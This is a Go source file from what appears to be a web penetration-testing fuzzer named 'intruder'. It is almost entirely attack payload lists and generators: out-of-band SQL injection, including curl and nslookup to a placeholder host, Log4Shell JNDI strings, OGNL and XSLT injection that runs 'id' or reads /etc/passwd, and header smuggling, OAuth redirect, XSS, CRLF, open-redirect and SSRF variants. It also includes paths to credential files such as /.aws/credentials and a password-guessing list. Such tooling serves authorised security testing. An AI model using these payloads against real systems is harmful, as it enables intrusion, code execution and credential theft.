package intruder

import (
	"fmt"
	"net/url"
	"strings"
)

// matrixWordlists holds curated additions and further context-specific lists.
// It is merged before the generated matrices so encoders can operate on the
// full curated set.
var matrixWordlists = map[string][]string{
	"sqli_oob": {
		`' UNION SELECT LOAD_FILE('\\\\{{OAST}}\\a')-- -`,
		`' AND LOAD_FILE('\\\\{{OAST}}\\a')-- -`,
		`'; SELECT LOAD_FILE('\\\\{{OAST}}\\a')-- -`,
		`' AND (SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.{{OAST}}\\a')))-- -`,
		`' AND LOAD_FILE(CONCAT('\\\\{{OAST}}\\a'))-- -`,
		`'; EXEC master..xp_dirtree '\\{{OAST}}\a'-- -`,
		`'; EXEC master..xp_fileexist '\\{{OAST}}\a'-- -`,
		`'; EXEC master..xp_subdirs '\\{{OAST}}\a'-- -`,
		`'; DECLARE @q varchar(99); SET @q='\\{{OAST}}\a'; EXEC master.dbo.xp_dirtree @q-- -`,
		`' AND 1=UTL_HTTP.REQUEST('http://{{OAST}}/')-- -`,
		`' AND 1=UTL_INADDR.GET_HOST_ADDRESS('{{OAST}}')-- -`,
		`' AND 1=DBMS_LDAP.INIT(('{{OAST}}',80))-- -`,
		`' AND 1=(SELECT UTL_HTTP.REQUEST('http://{{OAST}}/') FROM dual)-- -`,
		`'; SELECT * FROM dblink('host={{OAST}} dbname=x','SELECT 1') AS t(x int)-- -`,
		`'; COPY (SELECT '') TO PROGRAM 'curl http://{{OAST}}/'-- -`,
		`'; COPY (SELECT '') TO PROGRAM 'nslookup {{OAST}}'-- -`,
	},

	"log4shell_payloads": {
		`${jndi:ldap://{{OAST}}/a}`,
		`${jndi:ldaps://{{OAST}}/a}`,
		`${jndi:rmi://{{OAST}}/a}`,
		`${jndi:dns://{{OAST}}/a}`,
		`${jndi:iiop://{{OAST}}/a}`,
		`${jndi:ldap://127.0.0.1:1389/a}`,
		`${jndi:ldap://{{OAST}}:1389/a}`,
		`${jndi:ldap://{{OAST}}:636/a}`,
		`${${lower:j}ndi:ldap://{{OAST}}/a}`,
		`${${upper:j}ndi:ldap://{{OAST}}/a}`,
		`${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://{{OAST}}/a}`,
		`${${::-j}${::-n}${::-d}${::-i}:ldap://{{OAST}}/a}`,
		`${${env:BARFOO:-j}ndi:ldap://{{OAST}}/a}`,
		`${jndi:${lower:l}${lower:d}a${lower:p}://{{OAST}}/a}`,
		`${jndi:ldap://{{OAST}}/${hostName}}`,
		`${jndi:ldap://{{OAST}}/${env:USERNAME}}`,
		`${jndi:ldap://{{OAST}}/${sys:java.version}}`,
		`${jndi:ldap://{{OAST}}/${java:version}}`,
		`${jndi:ldap://{{OAST}}/a}${jndi:ldap://{{OAST}}/b}`,
		`${jndi:rmi:///{{OAST}}/a}`,
		`${jndi:ldap://{{OAST}}/a}${::-${::-j}}`,
		`${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//{{OAST}}/a}`,
		`${jndi:ldap://{{OAST}}:1389/Basic/Command/Base64/aWQ=}`,
	},

	"ognl_injection": {
		`%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Vexar','1')}`,
		`%{#a=(new java.lang.ProcessBuilder('id')).start()}`,
		`${new java.lang.ProcessBuilder('id').start()}`,
		`%{@java.lang.Runtime@getRuntime().exec('id')}`,
		`${@java.lang.Runtime@getRuntime().exec('id')}`,
		`%{#rt=@java.lang.Runtime@getRuntime(),#rt.exec('id')}`,
		`${#rt=@java.lang.Runtime@getRuntime(),#rt.exec('id')}`,
		`%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}`,
		`%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}`,
		`%{#context['com.opensymphony.xwork2.dispatcher.HttpServletRequest'].getSession()}`,
		`%{#session['user']}`,
		`${#session['user']}`,
		`%{#application['user']}`,
		`%{@java.lang.System@getenv()}`,
		`%{@java.lang.System@getProperty('user.dir')}`,
		`%{new java.io.File('/etc/passwd').exists()}`,
		`%{new java.io.File('/etc/passwd').canRead()}`,
		`%{(new java.io.BufferedReader(new java.io.FileReader('/etc/passwd'))).readLine()}`,
	},

	"xslt_injection": {
		`<xsl:value-of select="system-property('xsl:version')"/>`,
		`<xsl:value-of select="system-property('xsl:vendor')"/>`,
		`<xsl:value-of select="system-property('xsl:product-name')"/>`,
		`<xsl:value-of select="document('file:///etc/passwd')"/>`,
		`<xsl:value-of select="document('file:///c:/windows/win.ini')"/>`,
		`<xsl:value-of select="document('http://{{OAST}}/x')"/>`,
		`<xsl:copy-of select="document('file:///etc/passwd')"/>`,
		`<xsl:value-of select="unparsed-text('file:///etc/passwd')"/>`,
		`<xsl:value-of select="doc('file:///etc/passwd')"/>`,
		`<xsl:value-of select="php:function('system','id')"/>`,
		`<xsl:value-of select="php:function('file_get_contents','/etc/passwd')"/>`,
		`<xsl:template match="/"><xsl:copy-of select="document('file:///etc/passwd')"/></xsl:template>`,
		`<?xml-stylesheet type="text/xsl" href="http://{{OAST}}/x.xsl"?>`,
		`<xsl:include href="http://{{OAST}}/x.xsl"/>`,
		`<xsl:import href="http://{{OAST}}/x.xsl"/>`,
	},

	"web_cache_poison_headers": {
		`X-Forwarded-Host: {{ATTACKER_HOST}}`,
		`X-Forwarded-Scheme: {{ATTACKER_HOST}}`,
		`X-Forwarded-Proto: {{ATTACKER_HOST}}`,
		`X-Forwarded-Port: {{ATTACKER_HOST}}`,
		`X-Original-URL: /admin`,
		`X-Rewrite-URL: /admin`,
		`X-Override-URL: /admin`,
		`X-HTTP-Method-Override: PUT`,
		`X-HTTP-Method-Override: DELETE`,
		`X-Host: {{ATTACKER_HOST}}`,
		`X-Forwarded-Server: {{ATTACKER_HOST}}`,
		`X-Original-Host: {{ATTACKER_HOST}}`,
		`X-Backend-Host: {{ATTACKER_HOST}}`,
		`X-Forwarded-Prefix: /evil`,
		`X-Forwarded-Path: /evil`,
		`X-Original-Path: /evil`,
		`X-Rewrite-URL: https://{{ATTACKER_HOST}}`,
		`X-Forwarded-For: 127.0.0.1`,
		`X-Real-IP: 127.0.0.1`,
		`X-Client-IP: 127.0.0.1`,
		`Forwarded: for=127.0.0.1;host={{ATTACKER_HOST}};proto=https`,
		`X-Forwarded-Host: {{ATTACKER_HOST}}, {{TARGET_HOST}}`,
		`X-Forwarded-Host: {{TARGET_HOST}}, {{ATTACKER_HOST}}`,
	},

	"request_smuggling_headers": {
		`Transfer-Encoding: chunked`,
		`Transfer-Encoding: identity`,
		`Transfer-Encoding: chunked, identity`,
		`Transfer-Encoding: identity, chunked`,
		`Transfer-Encoding:	xchunked`,
		`Transfer-Encoding : chunked`,
		`Transfer-Encoding: chunked\r\nTransfer-Encoding: identity`,
		`Content-Length: 0`,
		`Content-Length: 6`,
		`Content-Length: 13`,
		`Content-Length: 0\r\nContent-Length: 6`,
		`Content-Length: 6\r\nContent-Length: 0`,
		`Transfer-Encoding: chunked\r\nContent-Length: 0`,
		`Transfer-Encoding: chunked\r\nTransfer-Encoding: identity`,
		`Content-Length: 6\r\nTransfer-Encoding: chunked`,
		`0\r\n\r\n`,
		`6\r\nVEXAR\r\n0\r\n\r\n`,
	},

	"mass_assignment_values": {
		`true`,
		`false`,
		`1`,
		`0`,
		`-1`,
		`admin`,
		`administrator`,
		`root`,
		`superadmin`,
		`user`,
		`guest`,
		`"admin"`,
		`["admin"]`,
		`{"role":"admin"}`,
		`{"isAdmin":true}`,
		`{"is_admin":true}`,
		`{"admin":true}`,
		`{"role":"admin"}`,
		`{"verified":true}`,
		`{"email_verified":true}`,
		`{"active":true}`,
		`{"status":"active"}`,
		`{"plan":"enterprise"}`,
		`{"tier":"premium"}`,
		`{"credits":999999}`,
		`{"balance":999999}`,
		`{"price":0}`,
		`{"amount":0}`,
		`{"discount":100}`,
		`{"permissions":["*"]}`,
		`{"scope":"*"}`,
		`{"org_id":1}`,
		`{"tenant_id":1}`,
		`{"user_id":1}`,
		`{"id":1}`,
		`{"id":"1"}`,
	},

	"oauth_fuzz_params": {
		`redirect_uri=https://{{ATTACKER_HOST}}`,
		`redirect_uri=//{{ATTACKER_HOST}}`,
		`redirect_uri=https://{{TARGET_HOST}}@{{ATTACKER_HOST}}`,
		`redirect_uri=https://{{ATTACKER_HOST}}%00.{{TARGET_HOST}}`,
		`client_id=admin`,
		`client_id=*`,
		`response_type=token`,
		`response_type=code`,
		`response_type=id_token`,
		`grant_type=password`,
		`grant_type=client_credentials`,
		`grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer`,
		`scope=openid profile email admin`,
		`scope=*`,
		`scope=admin`,
		`state=`,
		`nonce=`,
		`code=`,
		`refresh_token=`,
		`client_secret=`,
		`audience=https://{{ATTACKER_HOST}}`,
		`resource=https://{{ATTACKER_HOST}}`,
		`prompt=none`,
		`login_hint=admin`,
		`id_token_hint=`,
		`code_challenge=`,
		`code_challenge_method=plain`,
		`response_mode=form_post`,
		`request=`,
		`request_uri=https://{{ATTACKER_HOST}}`,
		`redirect_uri=https://{{ATTACKER_HOST}}&response_type=token`,
		`redirect_uri=//{{ATTACKER_HOST}}&scope=openid`,
	},

	"saml_markers": {
		`<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">`,
		`<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion">`,
		`<saml:NameID>admin</saml:NameID>`,
		`<Attribute Name="role"><AttributeValue>admin</AttributeValue></Attribute>`,
		`<SubjectConfirmationData NotOnOrAfter="2099-01-01T00:00:00Z">`,
		`<Conditions NotBefore="2000-01-01T00:00:00Z" NotOnOrAfter="2099-01-01T00:00:00Z">`,
		`<saml:Assertion ID="x"><saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject></saml:Assertion>`,
		`<samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>`,
	},

	"directory_common": {
		`/adminer.php`,
		`/adminer/`,
		`/.git/`,
		`/config.php.bak`,
		`/config.old`,
		`/config.save`,
		`/config~`,
		`/index.php.bak`,
		`/index.php.old`,
		`/index.php~`,
		`/backup/`,
		`/backups/`,
		`/backup.tar`,
		`/backup.rar`,
		`/backup.7z`,
		`/site.zip`,
		`/www.zip`,
		`/html.zip`,
		`/public_html.zip`,
		`/db.backup`,
		`/database.bak`,
		`/mysql.sql`,
		`/users.sql`,
		`/data.sql`,
		`/export.sql`,
		`/sql/`,
		`/logs/`,
		`/log/`,
		`/error.log`,
		`/access.log`,
		`/debug.log`,
		`/app.log`,
		`/api/v1/`,
		`/api/v2/`,
		`/api/v1/users`,
		`/api/v1/admin`,
		`/api/users`,
		`/api/admin`,
		`/api/config`,
		`/api/health`,
		`/api/metrics`,
		`/api/debug`,
		`/api/status`,
		`/api/version`,
		`/api/token`,
		`/api/login`,
		`/api/register`,
		`/rest/`,
		`/rest/api/`,
		`/rpc/`,
		`/soap/`,
		`/ws/`,
		`/websocket/`,
		`/socket.io/`,
		`/sockjs/`,
		`/graphql/`,
		`/graphql/graphiql`,
		`/v1/`,
		`/v2/`,
		`/v3/`,
		`/swagger/v1/swagger.json`,
		`/swagger-resources`,
		`/v2/api-docs`,
		`/v3/api-docs`,
		`/.well-known/`,
		`/.well-known/jwks.json`,
		`/.well-known/oauth-authorization-server`,
		`/.well-known/assetlinks.json`,
		`/.well-known/apple-app-site-association`,
		`/sitemap_index.xml`,
		`/feed/`,
		`/rss/`,
		`/atom.xml`,
		`/wp-json/`,
		`/wp-content/`,
		`/wp-config.php`,
		`/wp-config.php.bak`,
		`/wp-config.php~`,
		`/.htaccess`,
		`/.htpasswd`,
		`/web.config.bak`,
		`/appsettings.json`,
		`/appsettings.Development.json`,
		`/appsettings.Production.json`,
		`/config/app.php`,
		`/config/database.php`,
		`/config/secrets.yml`,
		`/secrets.yml`,
		`/docker-compose.yml`,
		`/docker-compose.yaml`,
		`/Dockerfile`,
		`/.dockerignore`,
		`/.gitignore`,
		`/.npmrc`,
		`/.yarnrc`,
		`/package.json`,
		`/package-lock.json`,
		`/composer.json`,
		`/composer.lock`,
		`/Gemfile`,
		`/Gemfile.lock`,
		`/requirements.txt`,
		`/Pipfile`,
		`/pyproject.toml`,
		`/go.mod`,
		`/go.sum`,
		`/pom.xml`,
		`/build.gradle`,
		`/gradle.properties`,
		`/Makefile`,
		`/README.md`,
		`/CHANGELOG.md`,
		`/LICENSE`,
		`/VERSION`,
		`/version`,
		`/version.json`,
		`/livez`,
		`/ping`,
		`/info`,
		`/env`,
		`/trace`,
		`/jolokia/`,
		`/jmx-console/`,
		`/web-console/`,
		`/invoker/`,
		`/struts/`,
		`/cgi-bin/php`,
		`/php-cgi`,
		`/phpinfo`,
		`/cmd.php`,
		`/upload.php`,
		`/file.php`,
		`/download.php`,
		`/proxy.php`,
		`/redirect.php`,
		`/logout.php`,
		`/register.php`,
		`/reset.php`,
		`/forgot.php`,
		`/admin.php`,
		`/administrator.php`,
		`/admin/index.php`,
		`/admin/login.php`,
		`/admin/config.php`,
		`/sitemap.xml.gz`,
		`/robots.txt.bak`,
		`/humans.txt`,
		`/.env.example`,
		`/.env.sample`,
		`/.env.bak`,
		`/.env.old`,
		`/.env.test`,
		`/.env.staging`,
		`/.env.prod`,
		`/.env.save`,
		`/config.js`,
		`/config.ts`,
		`/runtime-config.js`,
		`/env.js`,
		`/settings.js`,
		`/secrets.json`,
		`/credentials.json`,
		`/service-account.json`,
		`/firebase.json`,
		`/.firebase/`,
		`/.aws/config`,
		`/.aws/credentials`,
		`/.azure/`,
		`/.kube/config`,
		`/.ssh/`,
		`/.ssh/id_dsa`,
		`/.ssh/known_hosts`,
	},

	"common_passwords": {
		`superman1`,
		`batman1`,
		`starwars1`,
		`trustno1!`,
		`letmein1`,
		`welcome1`,
		`welcome12`,
		`password!`,
		`password@`,
		`password#`,
		`Password!`,
		`Password@123`,
		`P@ssword`,
		`P@ssword1`,
		`P@ssw0rd!`,
		`P@ssw0rd123`,
		`Admin123!`,
		`Admin@2025`,
		`Admin@2026`,
		`Root@123`,
		`Root@2025`,
		`Test@123`,
		`Test@2025`,
		`Guest@123`,
		`User@123`,
		`Qwerty@123`,
		`Qwerty123!`,
		`1qaz@WSX`,
		`1qaz@WSX3edc`,
		`1q2w3e4r5t`,
		`1q2w3e4r5t6y`,
		`q1w2e3r4t5`,
		`q1w2e3r4t5y6`,
		`a1b2c3d4`,
		`abcd1234!`,
		`abc123!`,
		`abc12345`,
		`abcdef123`,
		`password01`,
		`password02`,
		`password007`,
		`password2024`,
		`password2025`,
		`password2026`,
		`passw0rd1`,
		`passw0rd!`,
		`pa55word`,
		`pa55w0rd`,
		`p4ssword`,
		`p4ssw0rd`,
		`letmein!`,
		`letmein@123`,
		`welcome!`,
		`welcome@123`,
		`welcome2025`,
		`welcome2026`,
		`iloveyou1`,
		`iloveyou123`,
		`sunshine1`,
		`princess1`,
		`football1`,
		`baseball1`,
		`dragon1`,
		`monkey1`,
		`shadow1`,
		`master1`,
		`master@123`,
		`secret1`,
		`secret@123`,
		`changeme1`,
		`changeme!`,
		`default1`,
		`guest1`,
		`test1`,
		`test12`,
		`test12345`,
		`root1`,
		`toor1`,
		`admin1`,
		`admin12`,
		`admin1234`,
		`admin12345`,
		`admin!`,
		`admin@`,
		`admin@1`,
		`admin@12`,
		`admin@1234`,
		`admin2024`,
		`admin2025`,
		`admin2026`,
		`administrator1`,
		`administrator123`,
		`operator1`,
		`support1`,
		`service1`,
		`server1`,
		`system1`,
		`company1`,
		`company123`,
		`company@123`,
		`corp123`,
		`corp@123`,
		`office123`,
		`office@123`,
		`Welcome@123`,
		`Summer2023`,
		`Summer2025!`,
		`Winter2025!`,
		`Spring2026`,
		`Autumn2026`,
		`January2026`,
		`February2026`,
		`March2026`,
		`April2026`,
		`May2026`,
		`June2026`,
		`July2026`,
		`August2026`,
		`September2026`,
		`October2026`,
		`November2026`,
		`December2026`,
	},
}

// xssEncodedVariants encodes the core XSS payloads for query, HTML and JS
// contexts. These are the encodings that commonly survive different filter
// layers; the original payloads are already in the curated lists.
func xssEncodedVariants() []string {
	var base []string
	base = append(base, presetWordlists["xss_basic"]...)
	base = append(base, presetWordlists["xss_event_handlers"]...)
	base = append(base, presetWordlists["xss_svg"]...)
	base = append(base, presetWordlists["xss_tags"]...)
	base = append(base, presetWordlists["xss_attribute_context"]...)

	var out []string
	for _, p := range base {
		out = append(out,
			urlEncodeVariant(p),
			doubleURLEncodeVariant(p),
			htmlHexEntityVariant(p),
			htmlDecEntityVariant(p),
			jsHexEscapeVariant(p),
			jsUnicodeEscapeVariant(p),
		)
	}
	return out
}

func urlEncodeVariant(s string) string {
	return strings.ReplaceAll(url.QueryEscape(s), "+", "%20")
}

func doubleURLEncodeVariant(s string) string {
	return strings.ReplaceAll(url.QueryEscape(urlEncodeVariant(s)), "+", "%20")
}

func htmlHexEntityVariant(s string) string {
	return encodeEntities(s, true)
}

func htmlDecEntityVariant(s string) string {
	return encodeEntities(s, false)
}

func encodeEntities(s string, hexForm bool) string {
	var b strings.Builder
	b.Grow(len(s))
	for _, r := range s {
		switch r {
		case '&', '<', '>', '"', '\'':
			if hexForm {
				fmt.Fprintf(&b, "&#x%x;", r)
			} else {
				fmt.Fprintf(&b, "&#%d;", r)
			}
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}

func jsHexEscapeVariant(s string) string {
	return strings.NewReplacer(
		"<", `\x3c`, ">", `\x3e`, `"`, `\x22`, "'", `\x27`, "`", `\x60`, "&", `\x26`,
	).Replace(s)
}

func jsUnicodeEscapeVariant(s string) string {
	return strings.NewReplacer(
		"<", `\u003c`, ">", `\u003e`, `"`, `\u0022`, "'", `\u0027`, "`", `\u0060`, "&", `\u0026`,
	).Replace(s)
}

// xssTagEventMatrix crosses common tags and event handlers.
func xssTagEventMatrix() []string {
	tags := []string{
		"img", "svg", "body", "input", "details", "marquee", "video", "audio",
		"select", "textarea", "button", "a", "form", "math", "xss",
	}
	events := []string{
		"onerror", "onload", "onfocus", "onmouseover", "onclick", "ontoggle",
		"onbegin", "onstart", "onpageshow", "onpointerover", "onanimationstart",
	}
	bodies := []string{`alert(1)`, `confirm(1)`, `prompt(1)`, `alert(document.domain)`}
	var out []string
	for _, tag := range tags {
		for _, event := range events {
			for _, body := range bodies {
				out = append(out, "<"+tag+" "+event+"="+body+">")
			}
		}
	}
	for _, tag := range []string{"svg", "body", "details", "video", "audio", "form", "math"} {
		for _, event := range []string{"onload", "onerror", "ontoggle", "onbegin"} {
			for _, body := range bodies {
				out = append(out, "<"+tag+" "+event+"="+body+">X</"+tag+">")
			}
		}
	}
	return out
}

// xssScriptBodies bridges the small set of script bodies across tag wrappers.
func xssScriptBodies() []string {
	bodies := []string{
		`alert(1)`,
		`alert(document.domain)`,
		`alert(document.cookie)`,
		`confirm(1)`,
		`prompt(1)`,
		`eval('alert(1)')`,
		`top.alert(1)`,
		`self.alert(1)`,
		`window.alert(1)`,
		`(alert)(1)`,
		`alert?.call(null,1)`,
		`String.fromCharCode(97)+'lert(1)'`,
	}
	wrappers := [][2]string{
		{"<script>", "</script>"},
		{"<svg><script>", "</script></svg>"},
		{"<iframe srcdoc=\"<script>", "</script>\">"},
		{"<template><script>", "</script></template>"},
	}
	var out []string
	for _, body := range bodies {
		for _, w := range wrappers {
			out = append(out, w[0]+body+w[1])
		}
	}
	return out
}

// sqliWhitespaceVariants swaps whitespace tokens and comment terminators into
// common tautology/UNION/time payloads to exercise WAF normalisation.
func sqliWhitespaceVariants() []string {
	bases := []string{
		"' OR 1=1",
		"' AND 1=1",
		"' AND 1=2",
		"' UNION SELECT NULL",
		"' UNION SELECT NULL,NULL",
		"' UNION ALL SELECT NULL",
		"' AND SLEEP(5)",
		"1 OR 1=1",
		`" OR 1=1`,
		"' OR '1'='1",
	}
	spaces := []string{" ", "/**/", "%09", "%0a", "%0c", "%0d", "+", "%20", "%a0", "/*!*/"}
	comments := []string{"-- -", "#", "/*", ";--"}
	var out []string
	for _, base := range bases {
		for _, space := range spaces {
			obfuscated := strings.ReplaceAll(base, " ", space)
			for _, comment := range comments {
				out = append(out, obfuscated+" "+comment)
			}
		}
	}
	return out
}

func crlfVariants() []string {
	seps := []string{"%0d%0a", "%0a", "%0d", "%23%0d%0a", "%3f%0d%0a", "%E5%98%8A%E5%98%8D", "%0d%0a%20"}
	headers := []string{
		"X-Vexar: injected",
		"Set-Cookie: vexar=1",
		"Location: https://{{ATTACKER_HOST}}",
		"Content-Length: 0",
		"X-XSS-Protection: 0",
		"Content-Type: text/html",
		"Refresh: 0;url=https://{{ATTACKER_HOST}}",
	}
	var out []string
	for _, sep := range seps {
		for _, header := range headers {
			out = append(out, sep+header)
		}
	}
	return out
}

func openRedirectVariants() []string {
	schemes := []string{"https://", "http://", "//", "///", "////", "https:/", "https:", "/%2f", "/%5c", "\\/"}
	hosts := []string{"{{ATTACKER_HOST}}", "{{ATTACKER_HOST}}:443", "127.0.0.1", "[::1]", "{{ATTACKER_HOST}}%00.{{TARGET_HOST}}"}
	suffixes := []string{"", "/", "#{{TARGET_HOST}}", "?{{TARGET_HOST}}", "/.{{TARGET_HOST}}"}
	var out []string
	for _, scheme := range schemes {
		for _, host := range hosts {
			for _, suffix := range suffixes {
				out = append(out, scheme+host+suffix)
			}
		}
	}
	return out
}

// ssrfLoopbackPorts covers additional loopback representations.
func ssrfLoopbackPorts() []string {
	ports := []int{
		21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 465, 587, 993, 995,
		1433, 1521, 2049, 2375, 2376, 3000, 3306, 3389, 5000, 5432, 5601,
		5672, 5984, 6379, 7001, 8000, 8008, 8080, 8081, 8086, 8161, 8443,
		8888, 9000, 9042, 9090, 9200, 9300, 11211, 27017, 50000,
	}
	forms := []string{
		"http://127.0.0.1:%d/",
		"http://localhost:%d/",
		"http://[::1]:%d/",
		"https://127.0.0.1:%d/",
		"http://0.0.0.0:%d/",
	}
	var out []string
	for _, form := range forms {
		for _, p := range ports {
			out = append(out, fmt.Sprintf(form, p))
		}
	}
	return out
}
